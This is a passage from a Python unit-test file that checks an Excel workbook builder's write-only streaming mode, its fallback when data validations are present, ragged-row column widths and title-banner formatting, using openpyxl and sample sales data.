        wo_path = os.path.join(self.temp_dir.name, "wo_charts.xlsx")
        with patch(
            "excel_mcp.core.builder.workbook_session", wraps=workbook_session
        ) as spy_session:
            res = build_single_pass_workbook(
                filename=wo_path,
                sheets=[
                    {
                        "name": "Sales",
                        "headers": ["Month", "Revenue", "Profit"],
                        "rows": [["Jan", 1000, 300], ["Feb", 1500, 500]],
                        "auto_totals": True,
                        "auto_filter": True,
                        "freeze_panes": "A2",
                        "charts": [
                            {
                                "type": "bar",
                                "title": "Rev",
                                "data_column": 2,
                                "label_column": 1,
                            },
                            {
                                "type": "line",
                                "title": "Prof",
                                "data_column": 3,
                                "label_column": 1,
                                "position": "F2",
                            },
                        ],
                    }
                ],
            )
            self.assertTrue(spy_session.call_args.kwargs.get("write_only"))
            self.assertEqual(res.charts_created, 2)

        wb = openpyxl.load_workbook(wo_path)
        try:
            ws = wb["Sales"]
            self.assertEqual(len(ws._charts), 2)
            self.assertEqual(ws.auto_filter.ref, "A1:C3")
            self.assertEqual(ws.freeze_panes, "A2")
            self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        finally:
            wb.close()

        outline = inspect_workbook_outline(wo_path)
        self.assertEqual(outline.sheets[0].max_row, 4)
        self.assertEqual(outline.sheets[0].max_column, 3)
        self.assertEqual(outline.sheets[0].headers, ["Month", "Revenue", "Profit"])
        self.assertTrue(outline.sheets[0].has_formulas)

        # Fallback when any sheet sets data_validations
        dv_path = os.path.join(self.temp_dir.name, "dv_fallback.xlsx")
        with patch(
            "excel_mcp.core.builder.workbook_session", wraps=workbook_session
        ) as spy_session:
            build_single_pass_workbook(
                filename=dv_path,
                sheets=[
                    {"name": "Plain", "headers": ["A"], "rows": [[1]]},
                    {
                        "name": "Validated",
                        "headers": ["Status"],
                        "rows": [["Open"]],
                        "data_validations": [
                            {
                                "range": "A2:A2",
                                "type": "list",
                                "formula1": '"Open,Closed"',
                            }
                        ],
                    },
                ],
            )
            self.assertFalse(spy_session.call_args.kwargs.get("write_only"))

    def test_write_only_empty_and_ragged_rows_width_calculations(self) -> None:
        """Verify empty and ragged rows preserve num_cols and formula width rules in write-only mode."""
        target = os.path.join(self.temp_dir.name, "ragged_wo.xlsx")
        build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Ragged",
                    "headers": ["Item", "FormulaCol"],
                    "rows": [
                        [],
                        ["Short"],
                        ["A", "=SUM(B2:B2)", "Extra wide ragged cell value"],
                    ],
                    "auto_totals": ["FormulaCol"],
                }
            ],
            auto_fit=True,
        )

        wb = openpyxl.load_workbook(target)
        try:
            ws = wb["Ragged"]
            self.assertEqual(ws["A5"].value, "Total")
            self.assertEqual(ws["B5"].value, "=SUM(B2:B4)")
            # Formula width uses "123,456.78" (10 chars) + 4 = 14
            self.assertEqual(ws.column_dimensions["B"].width, 14)
            # Extra wide ragged column C: len("Extra wide ragged cell value") = 28 -> 28 + 4 = 32
            self.assertEqual(ws.column_dimensions["C"].width, 32)
        finally:
            wb.close()

    def test_write_only_title_banner_matches_standard_mode(self) -> None:
        """Verify titled sheets use write-only streaming and match standard mode output."""
        titled_sheet: dict[str, Any] = {
            "name": "Executive",
            "title": "Q4 Consolidated Financial Summary Report",
            "headers": ["Region", "Revenue", "Units"],
            "rows": [
                ["North", 15250.5, 42],
                ["South", 21400.0, 55],
            ],
            "currency_columns": ["Revenue"],
            "auto_totals": True,
            "freeze_panes": "A4",
            "auto_filter": True,
            "chart": {
                "type": "bar",
                "title": "Revenue",
                "data_column": 2,
                "label_column": 1,
            },
        }
        wo_path = os.path.join(self.temp_dir.name, "banner_wo.xlsx")
        std_path = os.path.join(self.temp_dir.name, "banner_std.xlsx")

        with patch(
            "excel_mcp.core.builder.workbook_session", wraps=workbook_session
        ) as spy_session:
            res_wo = build_single_pass_workbook(
                filename=wo_path, sheets=[titled_sheet], preset="corporate"
            )
            self.assertTrue(spy_session.call_args.kwargs.get("write_only"))
            self.assertEqual(res_wo.charts_created, 1)

        with patch(
            "excel_mcp.core.builder.workbook_session", wraps=workbook_session
        ) as spy_session:
            build_single_pass_workbook(
                filename=std_path,
                sheets=[
                    titled_sheet,
                    {
                        "name": "DVForce",
                        "headers": ["Flag"],
                        "rows": [["Y"]],
                        "data_validations": [
                            {
                                "range": "A2:A2",
                                "type": "list",
                                "formula1": '"Y,N"',
                            }
                        ],
                    },
                ],
                preset="corporate",
            )
            self.assertFalse(spy_session.call_args.kwargs.get("write_only"))

        wb_wo = openpyxl.load_workbook(wo_path)
        wb_std = openpyxl.load_workbook(std_path)
        try:
            ws_wo = wb_wo["Executive"]
            ws_std = wb_std["Executive"]
            self.assertEqual(
                {str(r) for r in ws_wo.merged_cells.ranges},
                {str(r) for r in ws_std.merged_cells.ranges},
            )
            self.assertEqual(ws_wo.auto_filter.ref, ws_std.auto_filter.ref)
            self.assertEqual(ws_wo.freeze_panes, ws_std.freeze_panes)
            self.assertEqual(len(ws_wo._charts), len(ws_std._charts))
            self.assertEqual(ws_wo["A1"].value, ws_std["A1"].value)
            self.assertEqual(ws_wo["A1"].font.size, ws_std["A1"].font.size)
            self.assertEqual(ws_wo["A1"].font.bold, ws_std["A1"].font.bold)
            self.assertEqual(
                ws_wo["A1"].fill.start_color.rgb, ws_std["A1"].fill.start_color.rgb
            )
            self.assertEqual(
                ws_wo.row_dimensions[1].height, ws_std.row_dimensions[1].height
            )
            for col_letter in ("A", "B", "C"):
                self.assertEqual(
                    ws_wo.column_dimensions[col_letter].width,
                    ws_std.column_dimensions[col_letter].width,
                )
            for row_idx in range(1, ws_std.max_row + 1):
                for col_idx in range(1, ws_std.max_column + 1):
                    self.assertEqual(
                        ws_wo.cell(row_idx, col_idx).value,
                        ws_std.cell(row_idx, col_idx).value,
                    )
        finally:
            wb_wo.close()
            wb_std.close()


if __name__ == "__main__":
    unittest.main()
